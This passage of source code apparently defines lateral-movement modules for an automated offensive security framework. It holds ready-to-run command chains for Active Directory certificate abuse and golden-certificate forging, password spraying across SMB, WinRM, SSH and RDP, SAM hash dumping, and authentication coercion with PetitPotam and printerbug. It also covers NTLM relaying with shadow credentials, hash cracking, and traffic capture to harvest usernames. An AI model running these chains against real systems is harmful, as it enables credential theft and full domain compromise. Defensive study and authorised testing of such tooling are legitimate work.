cap("lateral.adcs-abuse", "ADCS ABUSE",
    "Escalate through certificate templates and CA rights",
    "R3", "low", RHOST_DOM, [
        op("Adcs Enum", "lateral_adcs_abuse_enum.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -stdout >> {tmp} 2>&1"),
            cl("CA Name|Template"),
        ], noise="silent", timeout_class="long"),
        op("Vuln Templates", "lateral_adcs_abuse_vuln.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -vulnerable -stdout >> {tmp} 2>&1"),
            cl("ESC[0-9]|Vulnerable"),
        ], noise="silent", timeout_class="long"),
        op("Nxc Adcs", "lateral_adcs_abuse_nxc.txt", [
            seed_r(),
            ("nxc", "nxc ldap '{rhost}' -u '{username}' -p '{password}' -M adcs >> {tmp} 2>&1"),
            cl("CA|SUCCESS"),
        ], noise="silent"),
        op("Request Cert", "lateral_adcs_abuse_req.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy req -u '{username}@{domain}' -p '{password}' -ca '{ca}' -template '{template}' -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("Got certificate|Saved"),
        ], timeout_class="long"),
        op("Pfx Auth", "lateral_adcs_abuse_auth.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy auth -pfx administrator.pfx -dc-ip '{rhost}' >> {tmp} 2>&1"),
            cl("hash|Got TGT"),
        ], timeout_class="long"),
        op("Ca Objects", "lateral_adcs_abuse_ca.txt", [
            seed_r(),
            ("ldapsearch", "timeout 45 ldapsearch -x -H 'ldap://{rhost}' -D '{username}@{domain}' -w '{password}' -b 'CN=Configuration,DC={domain}' '(objectClass=pKIEnrollmentService)' name >> {tmp} 2>&1"),
            cl("^name:"),
        ], noise="silent"),
        op("Template Acl", "lateral_adcs_abuse_acl.txt", [
            seed_r(),
            ("ldapsearch", "timeout 45 ldapsearch -x -H 'ldap://{rhost}' -D '{username}@{domain}' -w '{password}' -b 'CN=Configuration,DC={domain}' '(objectClass=pKICertificateTemplate)' cn >> {tmp} 2>&1"),
            cl("^cn:"),
        ], noise="silent"),
        op("Pass The Cert", "lateral_adcs_abuse_ptc.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -k --use-kcache >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Golden Cert", "lateral_adcs_abuse_golden.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy forge -ca-pfx ca.pfx -upn 'administrator@{domain}' >> {tmp} 2>&1"),
            cl("Saved|pfx"),
        ], timeout_class="long"),
        op("Web Enrollment", "lateral_adcs_abuse_web.txt", [
            seed_r(),
            ("bash", "curl -sk -o /dev/null -w '%{http_code}\\n' --max-time 15 'http://{rhost}/certsrv/' >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Esc Report", "lateral_adcs_abuse_report.txt", [
            seed_r(),
            ("bash", "timeout 90 certipy find -u '{username}@{domain}' -p '{password}' -dc-ip '{rhost}' -vulnerable -json -out {artifacts}/adcs 2>&1 | tail -3 > {artifacts}/adcs_report.txt"),
            ("bash", "cat {artifacts}/adcs_report.txt >> {tmp}"),
            cl("Saved|adcs"),
        ], timeout_class="long", artifact=("{artifacts}/adcs.json", "json")),
    ])

cap("lateral.dns-internal-recon", "DNS INTERNAL RECON",
    "Enumerate internal DNS quietly for hosts and services",
    "R2", "silent", [{"key": "domain", "type": "domain", "required": True},
                      {"key": "dns-server", "type": "target", "required": False}], [
        op("Soa Pull", "lateral_dns_internal_recon_soa.txt", [
            ("printf", "printf 'domain=%s dns=%s\\n' '{domain}' '{dns-server}' > {tmp}"),
            ("dig", "dig +short SOA '{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("ns|hostmaster"),
        ], noise="silent"),
        op("Ns Pull", "lateral_dns_internal_recon_ns.txt", [
            ("printf", "printf 'ns\\n' > {tmp}"),
            ("dig", "dig +short NS '{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("\\."),
        ], noise="silent"),
        op("Dc Srv", "lateral_dns_internal_recon_dc.txt", [
            ("printf", "printf 'dc\\n' > {tmp}"),
            ("dig", "dig +short SRV '_ldap._tcp.dc._msdcs.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Kerberos Srv", "lateral_dns_internal_recon_krb.txt", [
            ("printf", "printf 'krb\\n' > {tmp}"),
            ("dig", "dig +short SRV '_kerberos._tcp.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Zone Transfer", "lateral_dns_internal_recon_axfr.txt", [
            ("printf", "printf 'axfr\\n' > {tmp}"),
            ("dig", "timeout 30 dig AXFR '{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("IN\\s+A|IN\\s+TXT"),
        ], noise="low"),
        op("Wildcard", "lateral_dns_internal_recon_wildcard.txt", [
            ("printf", "printf 'wild\\n' > {tmp}"),
            ("dig", "dig +short 'zzz-notreal.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\."),
        ], noise="silent"),
        op("Reverse Sweep", "lateral_dns_internal_recon_reverse.txt", [
            ("printf", "printf 'rev\\n' > {tmp}"),
            ("dnsrecon", "timeout 60 dnsrecon -d '{domain}' -n '{dns-server}' -t rvl >> {tmp} 2>&1"),
            cl("PTR|\\."),
        ], timeout_class="crawl"),
        op("Srv Enum", "lateral_dns_internal_recon_srv.txt", [
            ("printf", "printf 'srv\\n' > {tmp}"),
            ("dnsrecon", "timeout 60 dnsrecon -d '{domain}' -n '{dns-server}' -t srv >> {tmp} 2>&1"),
            cl("SRV|\\."),
        ], timeout_class="crawl"),
        op("Recursion Check", "lateral_dns_internal_recon_recursion.txt", [
            ("printf", "printf 'rec\\n' > {tmp}"),
            ("dig", "dig +short google.com @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+\\."),
        ], noise="silent"),
        op("Dns Map Artifact", "lateral_dns_internal_recon_map.txt", [
            ("printf", "printf 'map\\n' > {tmp}"),
            ("bash", "{ dig +short A '{domain}' @'{dns-server}'; dig +short MX '{domain}' @'{dns-server}'; dig +short TXT '{domain}' @'{dns-server}'; } > {artifacts}/dns_map.txt 2>/dev/null"),
            ("bash", "cat {artifacts}/dns_map.txt >> {tmp}"),
            cl("."),
        ], noise="silent", artifact=("{artifacts}/dns_map.txt", "txt")),
        op("Resolv Conf", "lateral_dns_internal_recon_resolv.txt", [
            ("printf", "printf 'resolv\\n' > {tmp}"),
            ("bash", "cat /etc/resolv.conf >> {tmp} 2>&1"),
            cl("nameserver"),
        ], noise="silent"),
    ])

cap("lateral.wmi-pivot", "WMI PIVOT",
    "Execute and enumerate through WMI with minimal disk footprint",
    "R2", "low", RHOST_CRED, [
        op("Wmi Shell", "lateral_wmi_pivot_shell.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'whoami' >> {tmp} 2>&1"),
            cl("nt authority|uid="),
        ], timeout_class="long"),
        op("Process List", "lateral_wmi_pivot_procs.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'tasklist' >> {tmp} 2>&1"),
            cl("System|svchost"),
        ], timeout_class="long"),
        op("Service List", "lateral_wmi_pivot_services.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'sc query type= service state= all' >> {tmp} 2>&1"),
            cl("SERVICE_NAME"),
        ], timeout_class="long"),
        op("Network Config", "lateral_wmi_pivot_network.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'ipconfig /all' >> {tmp} 2>&1"),
            cl("IPv4|Adapter"),
        ], timeout_class="long"),
        op("Shares", "lateral_wmi_pivot_shares.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'net share' >> {tmp} 2>&1"),
            cl("Share name"),
        ], timeout_class="long"),
        op("Local Users", "lateral_wmi_pivot_users.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'net user' >> {tmp} 2>&1"),
            cl("User accounts"),
        ], timeout_class="long"),
        op("Patch Level", "lateral_wmi_pivot_patch.txt", [
            seed_r(),
            ("bash", "timeout 90 wmiexec.py '{username}:{password}@{rhost}' 'systeminfo' >> {tmp} 2>&1"),
            cl("OS Name|Hotfix"),
        ], timeout_class="long"),
        op("Av Check", "lateral_wmi_pivot_av.txt", [
            seed_r(),
            ("bash", "timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'tasklist | findstr /i defender' >> {tmp} 2>&1"),
            cl("MsMpEng|Defender"),
        ], timeout_class="long"),
        op("Cred Verify", "lateral_wmi_pivot_cred.txt", [
            seed_r(),
            ("nxc", "nxc wmi '{rhost}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            cl(F_SESSION),
        ]),
        op("Dcom Shell", "lateral_wmi_pivot_dcom.txt", [
            seed_r(),
            ("bash", "timeout 60 dcomexec.py '{username}:{password}@{rhost}' 'hostname' >> {tmp} 2>&1"),
            cl("[A-Za-z0-9-]{3,}"),
        ], timeout_class="long"),
        op("Wmi Artifact", "lateral_wmi_pivot_artifact.txt", [
            seed_r(),
            ("bash", "{ echo 'host: {rhost}'; timeout 60 wmiexec.py '{username}:{password}@{rhost}' 'hostname && whoami' 2>/dev/null; } > {artifacts}/wmi_info.txt"),
            ("bash", "cat {artifacts}/wmi_info.txt >> {tmp}"),
            cl("host:"),
        ], timeout_class="long", artifact=("{artifacts}/wmi_info.txt", "txt")),
    ])

cap("lateral.credential-reuse-pivot", "CREDENTIAL REUSE PIVOT",
    "Spray proven credentials across the host inventory",
    "R3", "screaming", HOSTS, [
        op("Hosts Readback", "lateral_credential_reuse_hosts.txt", [
            ("printf", "printf 'hosts=%s user=%s\\n' '{hosts}' '{username}' > {tmp}"),
            ("bash", "wc -l '{hosts}' >> {tmp}"),
            ("bash", "head -5 '{hosts}' >> {tmp}"),
            cl("^[0-9]"),
        ], noise="silent"),
        op("Smb Spray", "lateral_credential_reuse_smb.txt", [
            ("printf", "printf 'smb spray\\n' > {tmp}"),
            ("nxc", "nxc smb '{hosts}' -u '{username}' -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|Pwn3d"),
        ], success="Pwn3d", timeout_class="long"),
        op("Winrm Spray", "lateral_credential_reuse_winrm.txt", [
            ("printf", "printf 'winrm spray\\n' > {tmp}"),
            ("nxc", "nxc winrm '{hosts}' -u '{username}' -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|Pwn3d"),
        ], timeout_class="long"),
        op("Mssql Spray", "lateral_credential_reuse_mssql.txt", [
            ("printf", "printf 'mssql spray\\n' > {tmp}"),
            ("nxc", "nxc mssql '{hosts}' -u '{username}' -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|Pwn3d"),
        ], timeout_class="long"),
        op("Ssh Spray", "lateral_credential_reuse_ssh.txt", [
            ("printf", "printf 'ssh spray\\n' > {tmp}"),
            ("nxc", "nxc ssh '{hosts}' -u '{username}' -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], timeout_class="long"),
        op("Ftp Spray", "lateral_credential_reuse_ftp.txt", [
            ("printf", "printf 'ftp spray\\n' > {tmp}"),
            ("nxc", "nxc ftp '{hosts}' -u '{username}' -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], timeout_class="long"),
        op("Rdp Spray", "lateral_credential_reuse_rdp.txt", [
            ("printf", "printf 'rdp spray\\n' > {tmp}"),
            ("nxc", "nxc rdp '{hosts}' -u '{username}' -p '{password}' --continue-on-success >> {tmp} 2>&1"),
            cl("\\[\\+\\]|SUCCESS"),
        ], timeout_class="long"),
        op("Admin Sweep", "lateral_credential_reuse_admin.txt", [
            ("printf", "printf 'admin sweep\\n' > {tmp}"),
            ("nxc", "nxc smb '{hosts}' -u '{username}' -p '{password}' >> {tmp} 2>&1"),
            ("bash", "grep -B1 'Pwn3d' {tmp} | grep -oE '([0-9]{1,3}\\.){3}[0-9]{1,3}' | sort -u > {artifacts}/admin_hosts.txt 2>/dev/null"),
            cl("Pwn3d|^[0-9]"),
        ], timeout_class="long", artifact=("{artifacts}/admin_hosts.txt", "txt")),
        op("First Admin Shell", "lateral_credential_reuse_shell.txt", [
            ("printf", "printf 'shell\\n' > {tmp}"),
            ("bash", "h=$(head -1 {artifacts}/admin_hosts.txt 2>/dev/null); [ -n \"$h\" ] && timeout 60 psexec.py '{username}:{password}@'\"$h\" 'whoami' >> {tmp} 2>&1"),
            cl("nt authority"),
        ], timeout_class="long"),
        op("Sam Dump All", "lateral_credential_reuse_sam.txt", [
            ("printf", "printf 'sam\\n' > {tmp}"),
            ("nxc", "nxc smb '{hosts}' -u '{username}' -p '{password}' --sam >> {tmp} 2>&1"),
            cl("NTLM|RID"),
        ], timeout_class="long"),
        op("Dc Detect", "lateral_credential_reuse_dc.txt", [
            ("printf", "printf 'dc\\n' > {tmp}"),
            ("nxc", "nxc smb '{hosts}' -u '{username}' -p '{password}' --users >> {tmp} 2>&1"),
            cl("Domain Users|SUCCESS"),
        ], timeout_class="long"),
        op("Reuse Report", "lateral_credential_reuse_report.txt", [
            ("printf", "printf 'report\\n' > {tmp}"),
            ("bash", "{ echo '# valid hosts'; cat {artifacts}/admin_hosts.txt 2>/dev/null; echo '# hits'; grep -c Pwn3d {outdir}/lateral_credential_reuse_*.txt 2>/dev/null | awk -F: '{s+=$2} END{print s+0}'; } > {artifacts}/reuse_report.txt"),
            ("bash", "cat {artifacts}/reuse_report.txt >> {tmp}"),
            cl("valid hosts|hits"),
        ], artifact=("{artifacts}/reuse_report.txt", "txt")),
    ])

cap("lateral.packet-capture-pivot", "PACKET CAPTURE PIVOT",
    "Mine live traffic for names, users and sessions",
    "R1", "silent", [{"key": "iface", "type": "text", "required": False, "default": ""}], [
        op("Smb Capture", "lateral_packet_capture_smb.txt", [
            ("printf", "printf 'iface=%s\\n' '{iface}' > {tmp}"),
            ("bash", "timeout 30 tcpdump -i '{iface}' -w {artifacts}/smb.pcap 'port 445' 2>/dev/null >> {tmp}"),
            ("bash", "ls -la {artifacts}/smb.pcap >> {tmp} 2>&1"),
            cl("pcap"),
        ], noise="silent", timeout_class="short", artifact=("{artifacts}/smb.pcap", "pcap")),
        op("Kerberos Capture", "lateral_packet_capture_krb.txt", [
            ("printf", "printf 'krb\\n' > {tmp}"),
            ("bash", "timeout 30 tcpdump -i '{iface}' -w {artifacts}/krb.pcap 'port 88' 2>/dev/null >> {tmp}"),
            ("bash", "ls -la {artifacts}/krb.pcap >> {tmp} 2>&1"),
            cl("pcap"),
        ], noise="silent", timeout_class="short", artifact=("{artifacts}/krb.pcap", "pcap")),
        op("Ntlm Users", "lateral_packet_capture_ntlm.txt", [
            ("printf", "printf 'ntlm\\n' > {tmp}"),
            ("bash", "timeout 25 tshark -r {artifacts}/smb.pcap -Y 'ntlmssp.auth.username' -T fields -e ntlmssp.auth.username -e ntlmssp.auth.domain >> {tmp} 2>&1"),
            cl("^[A-Za-z]"),
        ], noise="silent", timeout_class="short"),
        op("Kerb Users", "lateral_packet_capture_krbusers.txt", [
            ("printf", "printf 'krbusers\\n' > {tmp}"),
            ("bash", "timeout 25 tshark -r {artifacts}/krb.pcap -Y kerberos -T fields -e kerberos.CNameString >> {tmp} 2>&1"),
            cl("^[A-Za-z]"),
        ], noise="silent", timeout_class="short"),
        op("Hostnames", "lateral_packet_capture_hosts.txt", [
            ("printf", "printf 'hosts\\n' > {tmp}"),
            ("bash", "timeout 25 tshark -r {artifacts}/smb.pcap -Y 'nbns or smb' -T fields -e ip.src -e nbns.name >> {tmp} 2>&1"),
            cl("\\."),
        ], noise="silent", timeout_class="short"),
        op("Http Hosts", "lateral_packet_capture_http.txt", [
            ("printf", "printf 'http\\n' > {tmp}"),
            ("bash", "timeout 25 tshark -i '{iface}' -Y 'http.request' -T fields -e http.host -a duration:20 >> {tmp} 2>&1"),
            cl("\\."),
        ], noise="silent", timeout_class="short"),
        op("Conversation Stats", "lateral_packet_capture_conv.txt", [
            ("printf", "printf 'conv\\n' > {tmp}"),
            ("bash", "timeout 20 tshark -r {artifacts}/smb.pcap -q -z conv,tcp >> {tmp} 2>&1"),
            cl("<->"),
        ], noise="silent", timeout_class="short"),
        op("Passive Os", "lateral_packet_capture_p0f.txt", [
            ("printf", "printf 'p0f\\n' > {tmp}"),
            ("bash", "timeout 25 p0f -i '{iface}' >> {tmp} 2>&1"),
            cl("os|Windows|Linux"),
        ], noise="silent", timeout_class="short"),
        op("Broadcast Sample", "lateral_packet_capture_bcast.txt", [
            ("printf", "printf 'bcast\\n' > {tmp}"),
            ("bash", "timeout 20 tcpdump -nni '{iface}' -c 60 broadcast >> {tmp} 2>&1"),
            cl("IP"),
        ], noise="silent", timeout_class="short"),
        op("Top Talkers", "lateral_packet_capture_talkers.txt", [
            ("printf", "printf 'talkers\\n' > {tmp}"),
            ("bash", "timeout 20 tshark -r {artifacts}/smb.pcap -q -z ip_hosts,tree >> {tmp} 2>&1"),
            cl("\\."),
        ], noise="silent", timeout_class="short"),
        op("Capture Summary", "lateral_packet_capture_summary.txt", [
            ("printf", "printf 'summary\\n' > {tmp}"),
            ("bash", "{ echo '# captures'; ls -la {artifacts}/*.pcap 2>/dev/null; echo '# users'; grep -hE '^[A-Za-z]' {outdir}/lateral_packet_capture_ntlm.txt {outdir}/lateral_packet_capture_krbusers.txt 2>/dev/null | sort -u; } > {artifacts}/capture_summary.txt"),
            ("bash", "cat {artifacts}/capture_summary.txt >> {tmp}"),
            cl("captures|users"),
        ], artifact=("{artifacts}/capture_summary.txt", "txt")),
    ])

cap("lateral.coercion-trigger", "COERCION TRIGGER",
    "Force machine authentication out of hardened hosts",
    "R3", "medium", RHOST_CRED + [{"key": "listener", "type": "target", "required": False}], [
        op("Spooler Check", "lateral_coercion_trigger_spooler.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M spooler >> {tmp} 2>&1"),
            cl("SPOOLER|SUCCESS"),
        ], noise="silent"),
        op("Rpcdump", "lateral_coercion_trigger_rpc.txt", [
            seed_r(),
            ("bash", "timeout 60 rpcdump.py '{rhost}' >> {tmp} 2>&1"),
            cl("MS-RPRN|MS-EFSR"),
        ], noise="silent"),
        op("Petitpotam", "lateral_coercion_trigger_petit.txt", [
            seed_r(),
            ("bash", "timeout 45 petitpotam.py -u '{username}' -p '{password}' -d '{domain}' '{listener}' '{rhost}' >> {tmp} 2>&1"),
            cl("Got|coerce|triggered"),
        ], timeout_class="long"),
        op("Printerbug", "lateral_coercion_trigger_printer.txt", [
            seed_r(),
            ("bash", "timeout 45 printerbug.py '{domain}/{username}:{password}@{rhost}' '{listener}' >> {tmp} 2>&1"),
            cl("Got|coerce|triggered"),
        ], timeout_class="long"),
        op("Coercer Sweep", "lateral_coercion_trigger_coercer.txt", [
            seed_r(),
            ("bash", "timeout 90 coercer coerce --listener-ip '{listener}' --target-ip '{rhost}' -u '{username}' -p '{password}' -v >> {tmp} 2>&1"),
            cl("VULNERABLE|triggered"),
        ], timeout_class="long"),
        op("Webdav Check", "lateral_coercion_trigger_webdav.txt", [
            seed_r(),
            ("nxc", "nxc smb '{rhost}' -u '{username}' -p '{password}' -M webdav >> {tmp} 2>&1"),
            cl("WEBDAV|SUCCESS"),
        ], noise="silent"),
        op("Catch Auth", "lateral_coercion_trigger_catch.txt", [
            seed_r(),
            ("bash", "timeout 30 tcpdump -nni '{iface}' -c 20 'port 445' >> {tmp} 2>&1"),
            cl("IP|445"),
        ], noise="silent", timeout_class="short"),
        op("Relay Socks", "lateral_coercion_trigger_relay.txt", [
            seed_r(),
            ("bash", "timeout 60 ntlmrelayx.py -tf {artifacts}/relay_targets.txt -smb2support -socks >> {tmp} 2>&1"),
            cl("Servers started|socks"),
        ], timeout_class="long"),
        op("Relay Shadow", "lateral_coercion_trigger_shadow.txt", [
            seed_r(),
            ("bash", "timeout 60 ntlmrelayx.py -t 'ldaps://{rhost}' --shadow-credentials --shadow-target 'dc$' >> {tmp} 2>&1"),
            cl("Servers started|shadow"),
        ], timeout_class="long"),
        op("Crack Coerced", "lateral_coercion_trigger_crack.txt", [
            seed_r(),
            ("hashcat", "hashcat -m 5600 -a 0 {artifacts}/coerced.hash {wl:passwords} --quiet --potfile-disable >> {tmp} 2>&1"),
            cl("Recovered|:"),
        ], timeout_class="long"),
        op("Coercion Report", "lateral_coercion_trigger_report.txt", [
            seed_r(),
            ("bash", "{ echo \"target={rhost}\"; echo \"listener={listener}\"; grep -hE 'VULNERABLE|triggered|Got' {outdir}/lateral_coercion_trigger_*.txt 2>/dev/null | sort -u; } > {artifacts}/coercion_report.txt"),
            ("bash", "cat {artifacts}/coercion_report.txt >> {tmp}"),
            cl("target="),
        ], artifact=("{artifacts}/coercion_report.txt", "txt")),
    ])

cap("lateral.firewall-rule-recon", "FIREWALL RULE RECON",
    "Map filtering and egress without loud scans",
    "R2", "silent", [{"key": "rhost", "type": "target", "required": True}], [
        op("Ack Map", "lateral_firewall_ack.txt", [
            seed_r(),
            ("nmap", "nmap -sA -Pn -n -T3 --max-retries 1 -p1-1000 '{rhost}' >> {tmp} 2>&1"),
            cl("unfiltered|filtered"),
        ], noise="silent", timeout_class="crawl"),
        op("Ttl Probe", "lateral_firewall_ttl.txt", [
            seed_r(),
            ("bash", "timeout 20 hping3 -A -p443 -c 5 '{rhost}' >> {tmp} 2>&1"),
            cl("flags|ttl"),
        ], noise="silent", timeout_class="short"),
        op("Udp Probe", "lateral_firewall_udp.txt", [
            seed_r(),
            ("bash", "timeout 20 hping3 -2 -p53 -c 5 '{rhost}' >> {tmp} 2>&1"),
            cl("flags|ttl"),
        ], noise="silent", timeout_class="short"),
        op("Https Egress", "lateral_firewall_https.txt", [
            seed_r(),
            ("bash", "curl -sk --max-time 10 -o /dev/null -w '%{http_code}\\n' https://www.google.com >> {tmp} 2>&1"),
            cl("^[0-9]{3}"),
        ], noise="silent"),
        op("Dns Egress", "lateral_firewall_dns.txt", [
            seed_r(),
            ("bash", "dig +time=3 +tries=1 @8.8.8.8 example.com >> {tmp} 2>&1"),
            cl("ANSWER|status"),
        ], noise="silent"),
        op("Tcp Egress", "lateral_firewall_tcp.txt", [
            seed_r(),
            ("bash", "nc -zv -w 3 '{rhost}' 443 >> {tmp} 2>&1"),
            cl("succeeded|open|refused"),
        ], noise="silent"),
        op("Traceroute", "lateral_firewall_trace.txt", [
            seed_r(),
            ("bash", "timeout 40 traceroute -n -m 12 -q 1 '{rhost}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="low"),
        op("Local Rules", "lateral_firewall_local.txt", [
            seed_r(),
            ("bash", "iptables -S 2>/dev/null >> {tmp}"),
            ("bash", "nft list ruleset 2>/dev/null | head -40 >> {tmp}"),
            cl("ACCEPT|DROP|-A"),
        ], noise="silent"),
        op("Listening Services", "lateral_firewall_listen.txt", [
            seed_r(),
            ("bash", "ss -tlnp >> {tmp} 2>&1"),
            cl("LISTEN"),
        ], noise="silent"),
        op("Filtered Ports", "lateral_firewall_filtered.txt", [
            seed_r(),
            ("nmap", "nmap -sS -Pn -n -T2 --max-retries 1 -p22,80,443,445,3389,5985 '{rhost}' >> {tmp} 2>&1"),
            cl("filtered|closed|open"),
        ], noise="silent"),
        op("Egress Report", "lateral_firewall_report.txt", [
            seed_r(),
            ("bash", "{ echo \"target={rhost}\"; echo \"https=$(curl -sk -o /dev/null -w '%{http_code}' --max-time 8 https://www.google.com)\"; echo \"dns=$(dig +time=2 +tries=1 @8.8.8.8 example.com +short | head -1)\"; } > {artifacts}/egress_report.txt"),
            ("bash", "cat {artifacts}/egress_report.txt >> {tmp}"),
            cl("target="),
        ], artifact=("{artifacts}/egress_report.txt", "txt")),
    ])

cap("lateral.lateral-map-report", "LATERAL MAP REPORT",
    "Consolidate the pivot map and reachability picture",
    "R0", "silent", [{"key": "cidr", "type": "text", "required": False},
                      {"key": "rhost", "type": "target", "required": False}], [
        op("Host Inventory", "lateral_map_report_hosts.txt", [
            ("printf", "printf 'map\\n' > {tmp}"),
            ("bash", "{ cat {artifacts}/hosts.txt 2>/dev/null; cat {artifacts}/admin_hosts.txt 2>/dev/null; } | sort -u > {artifacts}/reachable.txt"),
            ("bash", "wc -l {artifacts}/reachable.txt >> {tmp}"),
            cl("^[0-9]"),
        ], noise="silent", artifact=("{artifacts}/reachable.txt", "txt")),
        op("Service Inventory", "lateral_map_report_services.txt", [
            ("printf", "printf 'services\\n' > {tmp}"),
            ("bash", "cat {outdir}/lateral_service_enumeration_*.txt 2>/dev/null | grep -E '^[0-9]+/tcp' | sort -u >> {tmp}"),
            cl("open"),
        ], noise="silent"),
        op("Session Inventory", "lateral_map_report_sessions.txt", [
            ("printf", "printf 'sessions\\n' > {tmp}"),
            ("bash", "cat {outdir}/*.txt 2>/dev/null | grep -iE 'Pwn3d|session opened|uid=0' | sort -u | head -40 >> {tmp}"),
            cl("Pwn3d|uid=0|session"),
        ], noise="silent"),
        op("Route Inventory", "lateral_map_report_routes.txt", [
            ("printf", "printf 'routes\\n' > {tmp}"),
            ("bash", "ip route >> {tmp} 2>&1"),
            cl("default|via|dev"),
        ], noise="silent", network=False),
        op("Tunnel Inventory", "lateral_map_report_tunnels.txt", [
            ("printf", "printf 'tunnels\\n' > {tmp}"),
            ("bash", "ss -tlnp >> {tmp} 2>&1"),
            cl("LISTEN"),
        ], noise="silent", network=False),
        op("Admin Reachability", "lateral_map_report_admin.txt", [
            ("printf", "printf 'admin\\n' > {tmp}"),
            ("bash", "cat {artifacts}/admin_hosts.txt >> {tmp} 2>/dev/null"),
            ("bash", "wc -l {artifacts}/admin_hosts.txt >> {tmp} 2>/dev/null"),
            cl("^[0-9]"),
        ], noise="silent"),
        op("Pivot Graph", "lateral_map_report_graph.txt", [
            ("printf", "printf 'graph\\n' > {tmp}"),
            ("bash", "{ echo 'digraph pivot {'; while read -r h; do echo \"  \\\"{lhost}\\\" -> \\\"$h\\\";\"; done < {artifacts}/reachable.txt 2>/dev/null; echo '}'; } > {artifacts}/pivot.dot 2>/dev/null"),
            ("bash", "head -20 {artifacts}/pivot.dot >> {tmp}"),
            cl("digraph|->"),
        ], noise="silent", artifact=("{artifacts}/pivot.dot", "dot")),
        op("Map Json", "lateral_map_report_json.txt", [
            ("printf", "printf 'json\\n' > {tmp}"),
            ("bash", "printf '{\"hosts\":%s,\"admin\":%s,\"lhost\":\"%s\"}\\n' \"$(wc -l < {artifacts}/reachable.txt 2>/dev/null || echo 0)\" \"$(wc -l < {artifacts}/admin_hosts.txt 2>/dev/null || echo 0)\" '{lhost}' > {artifacts}/lateral_map.json 2>/dev/null"),
            ("bash", "cat {artifacts}/lateral_map.json >> {tmp}"),
            cl("hosts"),
        ], noise="silent", artifact=("{artifacts}/lateral_map.json", "json")),
        op("Empty Check", "lateral_map_report_empty.txt", [
            ("printf", "printf 'empty\\n' > {tmp}"),
            ("bash", "for f in {outdir}/*.txt; do [ -s \"$f\" ] || echo \"empty $(basename $f)\"; done >> {tmp}"),
            cl("empty"),
        ], noise="silent"),
        op("Bundle", "lateral_map_report_bundle.txt", [
            ("printf", "printf 'bundle\\n' > {tmp}"),
            ("bash", "{ echo \"phase=lateral version=%s lhost={lhost}\"; echo '# reachable'; head -50 {artifacts}/reachable.txt 2>/dev/null; echo '# sessions'; head -30 {outdir}/lateral_map_report_sessions.txt 2>/dev/null; } > {artifacts}/lateral_bundle.txt"),
            ("bash", "sha256sum {artifacts}/lateral_bundle.txt >> {tmp}"),
            cl("^[0-9a-f]{32}"),
        ], artifact=("{artifacts}/lateral_bundle.txt", "txt")),
        op("Verify", "lateral_map_report_verify.txt", [
            ("printf", "printf 'verify\\n' > {tmp}"),
            ("bash", "ls -la {artifacts}/ 2>/dev/null | head -20 >> {tmp}"),
            cl("^[d-]"),
        ], noise="silent"),
    ], network=False)

cap("lateral.dns-discovery", "DNS DISCOVERY",
    "Discover domain controllers and services through DNS records",
    "R2", "silent", [{"key": "domain", "type": "domain", "required": True},
                      {"key": "dns-server", "type": "target", "required": False}], [
        op("Dc Mscdcs", "lateral_dns_discovery_dc.txt", [
            ("printf", "printf 'dc\\n' > {tmp}"),
            ("dig", "dig +short SRV '_ldap._tcp.dc._msdcs.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Kerberos", "lateral_dns_discovery_krb.txt", [
            ("printf", "printf 'krb\\n' > {tmp}"),
            ("dig", "dig +short SRV '_kerberos._tcp.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Global Catalog", "lateral_dns_discovery_gc.txt", [
            ("printf", "printf 'gc\\n' > {tmp}"),
            ("dig", "dig +short SRV '_gc._tcp.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Kpasswd", "lateral_dns_discovery_kpasswd.txt", [
            ("printf", "printf 'kpasswd\\n' > {tmp}"),
            ("dig", "dig +short SRV '_kpasswd._udp.{domain}' @'{dns-server}' >> {tmp} 2>&1"),
            cl("^[0-9]+ "),
        ], noise="silent"),
        op("Ldap Srv", "lateral_dns_discovery_ldap.txt", [
            ("printf", "printf 'ldap\\n' > {tmp}"),
